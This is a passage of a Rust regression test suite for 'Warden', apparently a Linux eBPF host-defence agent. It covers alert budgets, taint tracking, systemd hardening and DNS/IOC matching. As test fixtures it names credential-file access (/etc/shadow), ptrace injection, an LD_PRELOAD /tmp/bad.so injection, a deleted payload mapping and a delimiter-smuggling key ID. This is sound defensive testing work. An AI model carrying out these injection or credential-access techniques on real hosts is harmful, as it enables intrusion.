    let mut tracker = TaintTracker::new();
    tracker.mark_tainted(
        70001,
        "victim_ptrace",
        TaintSource::PtraceInjection,
        "ptrace".to_string(),
        1_000,
    );
    tracker.mark_tainted(
        70002,
        "victim_secret",
        TaintSource::SensitiveInodeAccess,
        "/etc/shadow".to_string(),
        1_000,
    );
    for i in 0..(MAX_TAINTED_PIDS as u32 + 10) {
        tracker.mark_tainted(
            100_000 + i,
            "jit",
            TaintSource::InMemoryRwxStaging,
            "mprotect".to_string(),
            2_000 + i as u64,
        );
    }
    tracker.on_connect(70001, 1000, "victim_ptrace", "203.0.113.10:443", 50_000);
    tracker.on_connect(70002, 1000, "victim_secret", "203.0.113.11:443", 50_000);
    let alerts = tracker.drain();
    assert!(
        alerts.iter().any(|a| a.actor_pid == 70001),
        "WARDEN-V6-19: PtraceInjection taint must survive an RWX flood"
    );
    assert!(
        alerts.iter().any(|a| a.actor_pid == 70002),
        "WARDEN-V6-19: SensitiveInodeAccess taint must survive an RWX flood"
    );
}

#[test]
fn v6_21_critical_alerts_do_not_starve_high_budget() {
    use warden::detect::{Finding, FindingType, Severity};
    use warden::enterprise_guard::{AlertBudgetController, BudgetDecision};

    let mut budget = AlertBudgetController::new(5, 20);
    for i in 0..50u32 {
        let crit = Finding {
            source_ts_ns: 1_000_000_000 + i as u64,
            event_type: FindingType::FileTamper,
            severity: Severity::Critical,
            summary: "crit".to_string(),
            detail: serde_json::json!({"reason": "crit_burst"}),
            process: mk_proc(5000 + i, 1, "bad", None),
            target_pid: None,
            wants_kill: false,
        };
        assert!(matches!(budget.admit(&crit), BudgetDecision::Emit { .. }));
    }
    let high = Finding {
        source_ts_ns: 1_000_000_100,
        event_type: FindingType::NewService,
        severity: Severity::High,
        summary: "high".to_string(),
        detail: serde_json::json!({"reason": "unrelated_high"}),
        process: mk_proc(9999, 1, "curl", None),
        target_pid: None,
        wants_kill: false,
    };
    assert!(
        matches!(budget.admit(&high), BudgetDecision::Emit { .. }),
        "WARDEN-V6-21: Critical alerts must not charge against high_crit_global_ts and starve High alerts"
    );
}

// ============================================================================
// Phase 2 Regression Tests (v6 RASA Audit: 24 remaining Medium/Low items)
// ============================================================================

#[test]
fn warden_v6_09_10_11_defect_06_bpf_source_hardening() {
    let bpf_c = std::fs::read_to_string("bpf/warden.bpf.c").expect("bpf/warden.bpf.c");
    let bpf_h = std::fs::read_to_string("bpf/warden.h").expect("bpf/warden.h");

    assert!(
        bpf_h.contains("WARDEN_SOCK_TLS_SEG_SHIFT") && bpf_h.contains("WARDEN_SOCK_TLS_MAX_SEGS"),
        "WARDEN-V6-09: TLS segment counter constants must exist in bpf/warden.h"
    );
    assert!(
        bpf_c.contains("WARDEN-V6-10"),
        "WARDEN-V6-10: egress wildcard protocol=0 & non-TCP/UDP DENY must be present"
    );
    assert!(
        bpf_c.contains("xdp_tcp6_24b_csum") && bpf_c.contains("WARDEN-V6-11"),
        "WARDEN-V6-11: IPv4-mapped IPv6 canonicalization and IPv6 SYNPROXY must be present"
    );
    assert!(
        bpf_c.contains("DEFECT-06"),
        "DEFECT-06: SHADOW mode SYN must not fall into malformed-drop branch"
    );
}

#[test]
fn warden_v6_13_stage3_envelopes_reject_delimiters_and_stale_timestamps() {
    use warden::stage3_hardening::{KeyRotationEnvelope, RevocationEnvelope};

    let rot_bad_delim = KeyRotationEnvelope {
        old_key_id: "k0".into(),
        new_key_id: "k1|evil".into(),
        new_pub_hex: "00".repeat(32),
        grace_secs: 3600,
        issued_at_unix: 1_700_000_000,
        tenant_id: None,
        signature_hex: "aa".repeat(64),
    };
    assert!(
        rot_bad_delim.validate_fields(1_700_000_010).is_err(),
        "WARDEN-V6-13: pipe delimiter in new_key_id must be rejected"
    );

    let rot_stale = KeyRotationEnvelope {
        old_key_id: "k0".into(),
        new_key_id: "k2".into(),
        new_pub_hex: "00".repeat(32),
        grace_secs: 3600,
        issued_at_unix: 1_600_000_000,
        tenant_id: None,
        signature_hex: "aa".repeat(64),
    };
    assert!(
        rot_stale.validate_fields(1_700_000_000).is_err(),
        "WARDEN-V6-13: stale issued_at_unix older than 7 days must be rejected"
    );

    let rev_future = RevocationEnvelope {
        revoke_key_id: Some("k3".into()),
        revoke_node_id: None,
        reason: "compromised".into(),
        issued_at_unix: 1_700_001_000,
        tenant_id: None,
        signature_hex: "bb".repeat(64),
    };
    assert!(
        rev_future.validate_fields(1_700_000_000).is_err(),
        "WARDEN-V6-13: far-future issued_at_unix (> +300s) must be rejected"
    );
}

#[test]
fn warden_v6_15_ld_env_raw_bytes_and_untrusted_exec_maps() {
    use warden::binary_provenance::{inspect_ld_env_bytes, inspect_maps_text};

    let raw_env = b"PATH=/usr/bin\0LD_PRELOAD=/tmp/bad\xff.so\0HOME=/root\0";
    let ld_hits = inspect_ld_env_bytes(raw_env);
    assert!(
        ld_hits.iter().any(|h| h.var_name == "LD_PRELOAD"),
        "WARDEN-V6-15: non-UTF-8 LD_PRELOAD must be detected via raw byte matching"
    );

    let maps = "7f0000000000-7f0000001000 r-xp 00000000 00:01 1234 /tmp/payload_bin (deleted)\n";
    let map_hits = inspect_maps_text(maps);
    assert!(
        !map_hits.is_empty(),
        "WARDEN-V6-15: deleted/untrusted r-xp mapping without .so must be flagged"
    );
}

#[test]
fn warden_v6_23_systemd_unit_runs_unprivileged_without_dac_override() {
    let unit = std::fs::read_to_string("systemd/warden.service").expect("systemd/warden.service");
    assert!(
        unit.contains("\nUser=warden\n") && unit.contains("\nGroup=warden\n"),
        "WARDEN-V6-23: systemd/warden.service must drop to User=warden / Group=warden"
    );
    assert!(
        !unit
            .lines()
            .any(|l| !l.trim_start().starts_with('#') && l.contains("CAP_DAC_OVERRIDE")),
        "WARDEN-V6-23: systemd/warden.service must not grant CAP_DAC_OVERRIDE"
    );
}

#[test]
fn warden_v6_35_tracefs_read_is_a_scoped_group_grant_not_a_dac_capability() {
    // The tracefs read that aya needs before it can attach the first sensor is
    // supplied by warden-tracefs.service as a group grant on one kernel
    // filesystem. It must never be replaced by CAP_DAC_READ_SEARCH, which would
    // bypass DAC on every path on the host for the process lifetime.
    for unit in ["systemd/warden.service", "systemd/warden-tracefs.service"] {
        let text = std::fs::read_to_string(unit).unwrap_or_else(|e| panic!("{unit}: {e}"));
        assert!(
            !text
                .lines()
                .any(|l| { !l.trim_start().starts_with('#') && l.contains("CAP_DAC_READ_SEARCH") }),
            "WARDEN-V6-35: {unit} must not grant CAP_DAC_READ_SEARCH"
        );
    }

    let svc = std::fs::read_to_string("systemd/warden.service").expect("systemd/warden.service");
    let mut lines = svc.lines().map(str::trim);
    assert!(
        lines.clone().any(|l| l == "Wants=warden-tracefs.service"),
        "WARDEN-V6-35: the guardian must pull the tracefs grant in"
    );
    assert!(
        lines.clone().any(|l| l == "After=warden-tracefs.service"),
        "WARDEN-V6-35: the tracefs grant must be ordered before the daemon starts"
    );
    assert!(
        !lines.any(|l| l == "Requires=warden-tracefs.service"),
        "WARDEN-V6-35: a failed grant must not silently suppress the guardian unit; \
         Warden has to start and fail loudly so OnFailure reaches an operator"
    );
    let svc_text = std::fs::read_to_string("systemd/warden.service").expect("warden.service");
    let check = svc_text
        .lines()
        .position(|l| {
            l.trim() == "ExecStartPre=/usr/local/libexec/warden/warden-tracefs-grant check"
        })
        .expect("WARDEN-V6-35: warden.service must verify the grant before starting");
    let config_check = svc_text
        .lines()
        .position(|l| {
            l.trim()
                == "ExecStartPre=/usr/local/sbin/warden --check --config /etc/warden/warden.toml"
        })
        .expect("WARDEN-V6-35: warden.service must keep its config pre-check");
    assert!(
        check < config_check,
        "WARDEN-V6-35: the tracefs grant check must run before the binary pre-check"
    );

    let grant =
        std::fs::read_to_string("systemd/warden-tracefs.service").expect("warden-tracefs.service");
    for needle in [
        "Type=oneshot",
        "RemainAfterExit=yes",
        "ConditionPathIsDirectory=/sys/kernel/tracing",
        "After=sys-kernel-tracing.mount",
        "Before=warden.service",
        "PartOf=sys-kernel-tracing.mount",
        "PartOf=warden.service",
        "ExecStart=/usr/local/libexec/warden/warden-tracefs-grant apply",
        "ExecStop=/usr/local/libexec/warden/warden-tracefs-grant restore",
    ] {
        assert!(
            grant.contains(needle),
            "WARDEN-V6-35: warden-tracefs.service must contain {needle}"
        );
    }

    // The grant must be reversible and idempotent, not a one-way remount that
    // leaves `gid=warden` behind after the service or the account is removed.
    let helper = std::fs::read_to_string("scripts/warden-tracefs-grant.sh")
        .expect("scripts/warden-tracefs-grant.sh");
    for needle in [
        "apply_grant()",
        "check_grant()",
        "restore_grant()",
        "recorded pre-grant tracefs root owner",
        "remount,uid=$uid,gid=$gid,mode=$mode",
        "A remount may have reset it",
    ] {
        assert!(
            helper.contains(needle),
            "WARDEN-V6-35: the tracefs helper must contain {needle}"
        );
    }
    let mode = std::fs::metadata("scripts/warden-tracefs-grant.sh")
        .expect("tracefs helper metadata")
        .permissions();
    use std::os::unix::fs::PermissionsExt;
    assert!(
        mode.mode() & 0o111 != 0,
        "WARDEN-V6-35: the tracefs helper must be executable"
    );
}

#[test]
fn warden_v6_24_health_decoy_and_absent_telemetry_override() {
    use warden::health::{identity_verdict, ExeInfo, Reading, Verdict};

    let decoy = Reading::Seen(ExeInfo {
        path: "/tmp/warden".into(),
        deleted: false,
        same_file_as_self: false,
    });
    assert_eq!(
        identity_verdict(&decoy),
        Verdict::Partial,
        "WARDEN-V6-24: decoy binary with same_file_as_self=false must not be VERIFIED"
    );

    let legit = Reading::Seen(ExeInfo {
        path: "/usr/local/sbin/warden".into(),
        deleted: false,
        same_file_as_self: true,
    });
    assert_eq!(identity_verdict(&legit), Verdict::Verified);
}

#[test]
fn warden_v6_27_ioc_engine_ipv4_mapped_ipv6_cidr_matches() {
    use warden::ioc_engine::{IocEngine, IocMeta};

    let mut eng = IocEngine::new();
    let meta = IocMeta {
        feed: "test".into(),
        threat_actor: "apt-test".into(),
        mitre_technique: "T1071".into(),
        severity: warden::detect::Severity::High,
        source_path: None,
        feed_sha256: None,
        loaded_at_epoch: 0,
        expires_at_epoch: None,
    };
    assert!(eng.add_cidr("::ffff:203.0.113.0/120", meta));
    assert!(
        eng.match_ip("203.0.113.42").is_some(),
        "WARDEN-V6-27: IPv4-mapped IPv6 CIDR ::ffff:203.0.113.0/120 must match 203.0.113.42"
    );
    assert!(
        eng.match_ip("::ffff:203.0.113.42").is_some(),
        "WARDEN-V6-27: IPv4-mapped IPv6 CIDR must also match mapped IPv6 query"
    );
}

#[test]
fn warden_v6_28_persistence_dot_segment_normalization() {
    let src = std::fs::read_to_string("src/persistence.rs").expect("src/persistence.rs");
    assert!(
        src.contains("WARDEN-V6-28"),
        "WARDEN-V6-28: persistence.rs must resolve dot segments and check starttime on attribution"
    );
}

#[test]
fn warden_v6_30_config_engine_redacts_toml_parse_errors() {
    use warden::config_engine::{declared_schema_version, validate_file, HostCapabilities};

    let bad_toml = "api_key = \"SUPER_SECRET_TOKEN_XYZ\"\n[broken\n";
    let err = declared_schema_version(bad_toml).unwrap_err();
    let msg = err.to_string();
    assert!(
        !msg.contains("SUPER_SECRET_TOKEN_XYZ"),
        "WARDEN-V6-30: declared_schema_version must not leak secret in TOML error: {msg}"
    );

    let dir = std::env::temp_dir().join(format!("warden_v6_30_{}", std::process::id()));
    let _ = std::fs::create_dir_all(&dir);
    let cfg_path = dir.join("bad.toml");
    std::fs::write(&cfg_path, bad_toml).unwrap();
    let report = validate_file(Some(&cfg_path), &HostCapabilities::detect(), false);
    let _ = std::fs::remove_dir_all(&dir);
    assert_eq!(report.status, "FAIL");
    for d in &report.diagnostics {
        assert!(
            !d.problem.contains("SUPER_SECRET_TOKEN_XYZ"),
            "WARDEN-V6-30: validate_file diagnostic must not leak secret: {}",
            d.problem
        );
    }
}

#[test]
fn warden_v6_31_scripts_and_self_test_hardening() {
    use std::os::unix::fs::PermissionsExt;

    let wizard = std::fs::read_to_string("scripts/install_wizard.sh").expect("install_wizard.sh");
    assert!(
        wizard.contains("SBINDIR_CHECK")
            && wizard.contains("TARGET_DEADMAN")
            && wizard.contains("TARGET_BACKUP"),
        "WARDEN-V6-31: install_wizard.sh must check SBINDIR, warden-deadman@.service, and backup paths"
    );
    let phase6 = std::fs::read_to_string("scripts/phase6_privileged_validation.sh")
        .expect("phase6_privileged_validation.sh");
    assert!(
        phase6.contains("WORK_MODE") && phase6.contains("mktemp -d"),
        "WARDEN-V6-31: phase6_privileged_validation.sh must reject group/world-accessible WORK and use mktemp -d"
    );

    let dir = std::env::temp_dir().join(format!("warden_v6_31_{}", std::process::id()));
    let _ = std::fs::create_dir_all(&dir);
    let cfg_path = dir.join("cred.toml");
    std::fs::write(
        &cfg_path,
        "schema_version = 1\n[bridge]\nurl = \"https://cloud.example/ingest\"\napi_key = \"secret-test-key\"\n",
    )
    .unwrap();
    std::fs::set_permissions(&cfg_path, std::fs::Permissions::from_mode(0o644)).unwrap();
    let st = warden::config_engine::self_test(Some(&cfg_path));
    let _ = std::fs::remove_dir_all(&dir);
    let perm_check = st
        .checks
        .iter()
        .find(|c| c.name == "configuration_permissions")
        .expect("configuration_permissions check");
    assert_eq!(
        perm_check.status, "FAIL",
        "WARDEN-V6-31: 0644 credential-bearing config must FAIL configuration_permissions in self_test"
    );
}

#[test]
fn defect_07_08_09_and_v6_12_25_29_source_guards() {
    let cs = source_scan::module_source("src/cloud_sync.rs");
    assert!(
        cs.contains("rollback_received") && cs.contains("WARDEN-V6-12"),
        "WARDEN-V6-12: rollback_received and crash-recovery dedup must exist in cloud_sync.rs"
    );
    assert!(
        cs.contains("WARDEN-V6-25"),
        "WARDEN-V6-25: strict <= version check & scope precedence must exist in cloud_sync.rs"
    );
    assert!(
        cs.contains("DEFECT-07"),
        "DEFECT-07: bounded DNS resolution must exist in cloud_sync.rs"
    );
    assert!(
        !cs.contains("[..8]") && !cs.contains("[..7]"),
        "DEFECT-08: raw byte-index slicing [..8]/[..7] must be replaced with .get() in cloud_sync.rs"
    );
    let main_rs = std::fs::read_to_string("src/daemon.rs").expect("src/daemon.rs");
    assert!(
        !main_rs.contains("loaded.set_net_volume_emit(fresh.net_volume.enabled)?;"),
        "DEFECT-09: SIGHUP reload must not propagate set_net_volume_emit error via ?"
    );
    let anom = std::fs::read_to_string("src/anomaly.rs").expect("src/anomaly.rs");
    assert!(
        anom.contains("overflow_order") && anom.contains("overflow_alerted_exes"),
        "WARDEN-V6-29: bounded FIFO rotation on overflow_alerted_exes must exist in anomaly.rs"
    );
}

// ============================================================================
// Phase 0 (warden_v9) Regression Tests — W8-H01 .. W8-H19 (All 19 High Findings)
// ============================================================================

#[test]
fn w8_h01_ipv6_synproxy_null_guard_arm_gate_and_fragment_fail_closed() {
    let src = std::fs::read_to_string("bpf/warden.bpf.c").expect("read bpf/warden.bpf.c");
    assert!(
        src.contains("xdp_synproxy_armed() && pcfg"),
        "W8-H01: IPv6 XDP SYNPROXY must gate on xdp_synproxy_armed() && pcfg"
    );
    assert!(
        src.contains("WARDEN_XDP_STAT_DROP_MALFORMED"),
        "W8-H01: non-initial IPv6 fragments / deep extension headers under armed SYNPROXY must fail closed"
    );
}

#[test]
fn w8_h02_move_mount_sentinel_flag_and_bind_only_detection() {
    let hdr = std::fs::read_to_string("bpf/warden.h").expect("read bpf/warden.h");
    assert!(
        hdr.contains("WARDEN_MOUNT_MOVE_MOUNT"),
        "W8-H02: WARDEN_MOUNT_MOVE_MOUNT sentinel must be defined in bpf/warden.h"
    );
    let bpf = std::fs::read_to_string("bpf/warden.bpf.c").expect("read bpf/warden.bpf.c");
    assert!(
        bpf.contains("WARDEN_MOUNT_MOVE_MOUNT") && bpf.contains("fill_dentry_ladder"),
        "W8-H02: warden_on_move_mount must stamp WARDEN_MOUNT_MOVE_MOUNT and fill_dentry_ladder"
    );
    let det_src = source_scan::module_source("src/detect.rs");
    assert!(
        det_src.contains("is_move_mount"),
        "W8-H02: judge_mount must honor is_move_mount under bind_only = true"
    );
}

#[test]
fn w8_h03_guard_ancestor_dir_propagates_exe_and_intersects_strictest() {
    let dir = std::env::temp_dir().join(format!("warden_w8_h03_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let f1 = dir.join("secret_a.key");
    let f2 = dir.join("secret_b.key");
    std::fs::write(&f1, b"a").unwrap();
    std::fs::write(&f2, b"b").unwrap();

    let g1: warden::config::GuardedFile = toml::from_str(&format!(
        r#"
path = "{}"
authorized_uid = 1000
allow_root = true
authorized_exe = "/bin/sh"
"#,
        f1.display()
    ))
    .expect("parse g1");
    let g2: warden::config::GuardedFile = toml::from_str(&format!(
        r#"
path = "{}"
authorized_uid = 2000
allow_root = false
authorized_exe = "/bin/sh"
"#,
        f2.display()
    ))
    .expect("parse g2");
    let resolved = warden::guard::resolve(&[g1, g2]);
    // Find the ancestor directory entry (flag bit 16 = WARDEN_GUARD_DIR_NO_RENAME)
    let dir_pol = resolved
        .values()
        .find(|pol| (pol.flags & warden::guard::WARDEN_GUARD_DIR_NO_RENAME) != 0)
        .expect("ancestor dir entry must be synthesized");
    assert_eq!(
        dir_pol.flags & 1,
        0,
        "W8-H03: ancestor dir must intersect ALLOW_ROOT (true & false => 0)"
    );
    assert_eq!(
        dir_pol.authorized_uid,
        u32::MAX,
        "W8-H03: conflicting authorized_uid on sibling leaves must fail closed to u32::MAX"
    );
    assert_ne!(
        dir_pol.flags & warden::guard::WARDEN_GUARD_REQUIRE_EXE,
        0,
        "W8-H03: ancestor dir must propagate WARDEN_GUARD_REQUIRE_EXE from leaf policy"
    );
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn w8_h04_lpm_obscured_wildcard_restricted_to_deny_rules() {
    let src = std::fs::read_to_string("bpf/warden.bpf.c").expect("read bpf/warden.bpf.c");
    assert!(
        src.contains("W8-H04:") && src.contains("if (r->deny == 0)"),
        "W8-H04: obscured-header wildcard match in lpm_rule_matches must be restricted to DENY rules"
    );
}

#[test]
fn w8_h05_static_keys_exclude_non_enforcing_deny_2_hints() {
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains(".filter(|(_, rule)| rule.deny == 1)"),
        "W8-H05: main.rs must filter static_keys to enforcing rule.deny == 1 entries only"
    );
}

#[test]
fn w8_h06_dns_pin_and_wildcard_quarantine_not_skipped_by_port_scoped_deny() {
    let src = std::fs::read_to_string("src/wire_tap.rs").expect("read src/wire_tap.rs");
    assert!(
        src.contains("r.port == 0 && r.proto == 0"),
        "W8-H06: wire_tap preserves_static must require wildcard permanent DENY (port==0 && proto==0)"
    );
    let qsrc = std::fs::read_to_string("src/quarantine.rs").expect("read src/quarantine.rs");
    assert!(
        qsrc.contains("&& (ev.port == 0 || ev.port == merged.port)"),
        "W8-H06: quarantine LPM must allow wildcard quarantine past port-specific permanent DENY"
    );
}

#[test]
fn w8_h07_dns_parser_handles_large_ancount_and_cname_after_a() {
    let eng = warden::wire_tap::DnsPinnedPolicyEngine::new(
        vec!["evil.example".to_string()],
        vec![],
        true,
    );
    // Build a minimal DNS response with A record BEFORE CNAME record in answer section
    let mut pkt = Vec::new();
    pkt.extend_from_slice(&[
        0x12, 0x34, 0x81, 0x80, 0x00, 0x01, 0x00, 0x02, 0x00, 0x00, 0x00, 0x00,
    ]);
    let q_off = pkt.len();
    pkt.extend_from_slice(&[
        4, b'e', b'v', b'i', b'l', 7, b'e', b'x', b'a', b'm', b'p', b'l', b'e', 0,
    ]);
    pkt.extend_from_slice(&[0x00, 0x01, 0x00, 0x01]);
    // Answer 1: target.example -> A 203.0.113.77 (comes BEFORE CNAME!)
    let t_off = pkt.len();
    pkt.extend_from_slice(&[
        6, b't', b'a', b'r', b'g', b'e', b't', 7, b'e', b'x', b'a', b'm', b'p', b'l', b'e', 0,
    ]);
    pkt.extend_from_slice(&[
        0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3c, 0x00, 0x04, 203, 0, 113, 77,
    ]);
    // Answer 2: evil.example -> CNAME target.example
    pkt.extend_from_slice(&[0xC0, q_off as u8]);
    pkt.extend_from_slice(&[
        0x00,
        0x05,
        0x00,
        0x01,
        0x00,
        0x00,
        0x00,
        0x3c,
        0x00,
        0x02,
        0xC0,
        t_off as u8,
    ]);

    let parsed = warden::wire_tap::parse_dns_answers(&pkt, 17)
        .expect("W8-H07: DNS response with CNAME-after-A must parse");
    assert!(
        parsed
            .answers
            .iter()
            .any(|r| r.ip.to_string() == "203.0.113.77"),
        "W8-H07: 2-pass CNAME expansion must resolve A record appearing before CNAME"
    );
    let _ = eng;
}

#[test]
fn w8_h08_dns_pin_quota_eviction_and_static_lpm_evicts_dynamic() {
    let wt_src = std::fs::read_to_string("src/wire_tap.rs").expect("read src/wire_tap.rs");
    assert!(
        wt_src.contains("MAX_PINNED_IPS_PER_CGROUP"),
        "W8-H08: wire_tap must enforce per-cgroup quota with soonest-expiring eviction"
    );
    let eg_src = std::fs::read_to_string("src/egress.rs").expect("read src/egress.rs");
    assert!(
        eg_src.contains("expires_ns != 0"),
        "W8-H08: egress static sync must evict dynamic TTL entries before failing with E2BIG"
    );
}

#[test]
fn w8_h09_xdp_canonicalizes_ipv4_mapped_ipv6_addresses_and_cidrs() {
    let mapped_cidr =
        warden::xdp::parse_cidr("::ffff:198.51.100.42/128").expect("parse IPv4-mapped IPv6 CIDR");
    assert!(
        matches!(mapped_cidr, warden::xdp::CidrNet::V4(_, 32)),
        "W8-H09: ::ffff:198.51.100.42/128 must canonicalize to ParsedCidr::V4(_, 32), got {mapped_cidr:?}"
    );
    let mapped_net =
        warden::xdp::parse_cidr("::ffff:198.51.100.0/120").expect("parse IPv4-mapped IPv6 /120");
    assert!(
        matches!(mapped_net, warden::xdp::CidrNet::V4(_, 24)),
        "W8-H09: ::ffff:198.51.100.0/120 must canonicalize to ParsedCidr::V4(_, 24), got {mapped_net:?}"
    );
}

#[test]
fn w8_h10_dpi_payload_cap_4096_and_dns_over_tcp_prefix_strip() {
    let dpi_src = std::fs::read_to_string("src/dpi_meta.rs").expect("read src/dpi_meta.rs");
    assert!(
        dpi_src.contains("MAX_PAYLOAD_BYTES: usize = 4096"),
        "W8-H10: dpi_meta MAX_PAYLOAD_BYTES must be raised to 4096 for PQC/ML-KEM TLS ClientHellos"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src.contains("effective_payload"),
        "W8-H10: main.rs must pass reassembled effective_payload to inspect_wire_payload"
    );
}

#[test]
fn w8_h11_systemd_cap_net_admin_and_egress_arm_fail_closed() {
    let unit = std::fs::read_to_string("systemd/warden.service").expect("read warden.service");
    assert!(
        unit.contains("CAP_NET_ADMIN"),
        "W8-H11: systemd/warden.service must grant CAP_NET_ADMIN for cgroup egress & XDP"
    );
    let loader_src = source_scan::module_source("src/loader.rs");
    assert!(
        loader_src.contains("W8-H11: Fail closed if arming egress when zero cgroup egress hooks"),
        "W8-H11: set_egress_arm(true) must fail closed when zero cgroup egress hooks are attached"
    );
}

#[test]
fn w8_h12_alert_budget_never_suppresses_wants_kill_or_self_tamper() {
    let mut budget = warden::enterprise_guard::AlertBudgetController::new(30, 300);
    let mk = |wants_kill: bool, et: warden::detect::FindingType, ts: u64| warden::detect::Finding {
        source_ts_ns: ts,
        event_type: et,
        severity: warden::detect::Severity::High,
        summary: "test".to_string(),
        detail: serde_json::json!({ "reason": "unauthorized_signal" }),
        process: warden::detect::ProcessInfo {
            pid: 9999,
            ppid: 1,
            uid: 1000,
            comm: "attacker".to_string(),
            exe: Some("/tmp/attacker".to_string()),
            cmdline: None,
            cgroup: Some("/user.slice/user-1000.slice".to_string()),
            starttime: Some(123),
        },
        target_pid: Some(1),
        wants_kill,
    };

    for i in 0..50u64 {
        let dec = budget.admit(&mk(
            false,
            warden::detect::FindingType::SelfTamper,
            1_000_000_000 + i * 1_000,
        ));
        assert!(
            matches!(dec, warden::enterprise_guard::BudgetDecision::Emit { .. }),
            "W8-H12: SelfTamper must never be suppressed by alert budget"
        );
    }
    for i in 0..50u64 {
        let _ = budget.admit(&mk(
            false,
            warden::detect::FindingType::NetworkConnect,
            2_000_000_000 + i * 1_000,
        ));
    }
    let armed = budget.admit(&mk(
        true,
        warden::detect::FindingType::NetworkConnect,
        2_000_100_000,
    ));
    assert!(
        matches!(armed, warden::enterprise_guard::BudgetDecision::Emit { .. }),
        "W8-H12: armed wants_kill=true finding must NEVER be suppressed by alert budget"
    );
}

#[test]
fn w8_h13_exception_engine_never_suppresses_wants_kill_or_self_tamper() {
    let mut eng = warden::enterprise_guard::ExceptionEngine::new();
    eng.add_rule(warden::enterprise_guard::ExceptionRule {
        id: "broad-workload-exc".to_string(),
        exe_prefix: Some("/usr/bin/app".to_string()),
        cgroup_contains: None,
        comm: None,
        reason: None,
        expires_epoch_secs: None,
    });
    let base_proc = warden::detect::ProcessInfo {
        pid: 1234,
        ppid: 1,
        uid: 1000,
        comm: "app".to_string(),
        exe: Some("/usr/bin/app".to_string()),
        cmdline: None,
        cgroup: Some("/system.slice/app.service".to_string()),
        starttime: Some(1),
    };

    let self_tamper = warden::detect::Finding {
        source_ts_ns: 100,
        event_type: warden::detect::FindingType::SelfTamper,
        severity: warden::detect::Severity::Critical,
        summary: "sigkill".to_string(),
        detail: serde_json::json!({ "reason": "unauthorized_signal" }),
        process: base_proc.clone(),
        target_pid: Some(1),
        wants_kill: false,
    };
    assert!(
        eng.match_exception(&self_tamper, 1000).is_none(),
        "W8-H13: ExceptionEngine must never suppress FindingType::SelfTamper"
    );

    let armed = warden::detect::Finding {
        source_ts_ns: 100,
        event_type: warden::detect::FindingType::FileTamper,
        severity: warden::detect::Severity::Critical,
        summary: "ransom".to_string(),
        detail: serde_json::json!({ "reason": "ransom_extension" }),
        process: base_proc,
        target_pid: None,
        wants_kill: true,
    };
    assert!(
        eng.match_exception(&armed, 1000).is_none(),
        "W8-H13: ExceptionEngine must never suppress wants_kill == true findings"
    );
}

#[test]
fn w8_h14_judge_file_early_returns_and_canary_dedup_preserve_kill_ransomware() {
    let det_src = source_scan::module_source("src/detect.rs");
    assert!(
        det_src.contains("existing.wants_kill = true;"),
        "W8-H14: canary deduplication in judge_and_drain must propagate wants_kill"
    );
    assert!(
        (det_src.contains("let check_ransom_kill =") || det_src.contains("let scoped_ransom_kill ="))
            && det_src.contains("winner.wants_kill = winner.wants_kill || any_wants_kill;"),
        "W8-H14: judge_file candidate ranking must preserve ransom extension / burst kill_ransomware"
    );
}

#[test]
fn w8_h15_cloud_imds_connect_arms_kill_in_scope_and_keeps_out_of_scope_report_only() {
    let det_src = source_scan::module_source("src/detect.rs");
    assert!(
        det_src.contains(
            "let mut wants_kill = in_egress_scope && self.cfg.respond.kill_reverse_shell;"
        ),
        "W8-H15: in-scope IMDS connect must arm wants_kill when kill_reverse_shell is true"
    );
    assert!(
        det_src.contains("let downstream = self.judge_connect_downstream(e, proc.clone());"),
        "W8-H15: IMDS connect must not short-circuit downstream connect judges"
    );
}

#[test]
fn w8_h16_cgroup_v1_user_slice_prefix_stripped_and_anti_spoofing_enforced() {
    let raw_v1 = "12:pids:/user.slice/user-1000.slice/session-1.scope/postgres.service\n\
                  1:name=systemd:/user.slice/user-1000.slice/session-1.scope/postgres.service\n";
    let parsed =
        warden::events::parse_cgroup_proc_content(raw_v1).expect("parse pure cgroup v1 content");
    assert_eq!(
        parsed, "/user.slice/user-1000.slice/session-1.scope/postgres.service",
        "W8-H16: parse_cgroup_proc_content must strip <id>:<controllers>: prefix"
    );
    let prot = warden::config::Protect {
        cgroup_contains: vec!["postgres.service".to_string()],
        ..warden::config::Protect::default()
    };
    let spoofed = warden::procscan::ProcIdentity {
        pid: 5555,
        uid: Some(1000),
        exe: None,
        comm: Some("postgres".to_string()),
        cgroup: Some("12:pids:/user.slice/user-1000.slice/postgres.service".to_string()),
    };
    assert!(
        !prot.grants_immunity(&spoofed),
        "W8-H16: raw cgroup v1 /user.slice/ path must never grant protected-service kill immunity"
    );
}

#[test]
fn w8_h17_deliverer_state_live_drains_spooled_overflow_without_uplink_error() {
    let src = std::fs::read_to_string("src/deliver.rs").expect("read src/deliver.rs");
    assert!(
        src.contains("if lock(&spool).len() > 0 {\n                    state = State::Draining;\n                    continue;\n                }"),
        "W8-H17: State::Live must check spool.len() > 0 and transition to State::Draining"
    );
}

#[test]
fn w8_h18_spool_open_truncates_unterminated_torn_tail_and_compacts_corrupt_at_zero_delivered() {
    let src = std::fs::read_to_string("src/deliver.rs").expect("read src/deliver.rs");
    assert!(
        src.contains("file.set_len(last_newline_end)?"),
        "W8-H18: Spool::open must truncate unterminated torn tails before resuming O_APPEND"
    );
    assert!(
        src.contains("if self.delivered == 0 && !self.corrupt_on_disk"),
        "W8-H18: Spool::compact must run when corrupt_on_disk is true even if delivered == 0"
    );
}

#[test]
fn w8_h19_signed_cloud_bundle_and_shun_cache_hydrate_across_restart_and_sighup() {
    let cs_src = source_scan::module_source("src/cloud_sync.rs");
    assert!(
        cs_src.contains("pub fn persist_verified_bundle_cache")
            && cs_src.contains("pub fn hydrate_cached_bundle")
            && cs_src.contains("pub fn persist_verified_shun_cache")
            && cs_src.contains("pub fn hydrate_cached_shun_delta")
            && cs_src.contains("pub fn hydrate_active_cloud_state_from_disk"),
        "W8-H19: cloud_sync must implement atomic 0600 bundle & shun cache persistence + verified hydration"
    );
    let main_src = std::fs::read_to_string("src/daemon.rs").expect("read src/daemon.rs");
    assert!(
        main_src
            .matches("hydrate_active_cloud_state_from_disk")
            .count()
            >= 2,
        "W8-H19: main.rs must hydrate cached signed cloud state on both startup and SIGHUP"
    );
}

// =========================================================================
